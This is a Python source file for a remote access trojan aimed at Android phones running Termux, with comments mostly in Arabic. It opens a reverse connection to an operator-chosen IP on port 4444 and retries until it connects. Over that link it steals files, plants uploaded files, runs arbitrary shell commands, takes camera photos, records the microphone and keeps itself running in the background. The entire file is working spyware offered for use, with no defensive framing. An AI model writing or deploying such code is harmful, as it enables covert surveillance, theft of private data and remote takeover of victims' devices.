import socket
import os
import subprocess
import sys
import time
import shutil

# استبدل هذا بالعنوان IP الخاص بجهازك (يجب أن يكون متاحاً للاتصال)
# ملاحظة: لجعله يعمل عبر الإنترنت، تحتاج لتوجيه المنافذ (Port Forwarding) أو استخدام خدمة مثل ngrok
SERVER_IP = 'YOUR_PHONE_IP_HERE' 
SERVER_PORT = 4444

def connect():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((SERVER_IP, SERVER_PORT))
        return s
    except:
        time.sleep(5)
        return connect()

s = connect()

while True:
    command = s.recv(1024).decode()
    
    if command.startswith('download '):
        #下载文件
        filename = command[9:]
        try:
            with open(filename, 'rb') as f:
                s.send(f.read())
        except:
            s.send(b"File not found")

    elif command.startswith('upload '):
        # رفع ملف (يمكن استخدامه لنشر ملفات أخرى)
        filename = command[7:]
        with open(filename, 'wb') as f:
            while True:
                chunk = s.recv(1024)
                if not chunk: break
                f.write(chunk)
        s.send(b"Uploaded successfully")

    elif command.startswith('cmd '):
        # تنفيذ أوامر النظام
        cmd = command[4:]
        output = subprocess.getoutput(cmd)
        s.send(output.encode())

    elif command == 'get_camera':
        # التقاط صورة باستخدام Camera API في Termux أو Android
        # ملاحظة: هذا يتطلب صلاحيات الكاميرا
        os.system('termux-camera-photo photo.jpg')
        if os.path.exists('photo.jpg'):
            with open('photo.jpg', 'rb') as f:
                s.send(f.read())
            os.remove('photo.jpg')

    elif command == 'get_mic':
        # تسجيل صوت
        os.system('termux-tts-speak "Recording started"') # كمثال
        # هنا نستخدم أمر تسجيل الصوت الفعلي
        os.system('termux-media-record -f audio.wav')
        time.sleep(5) # تسجيل 5 ثواني
        os.system('killall termux-media-record')
        
        if os.path.exists('audio.wav'):
            with open('audio.wav', 'rb') as f:
                s.send(f.read())
            os.remove('audio.wav')

    elif command == 'persist':
        # جعل التطبيق يعمل في الخلفية
        os.system('am startservice --user 0 -n com.termux/com.termux.app.ServiceTermux')
        
    elif command == 'exit':
        s.close()
        break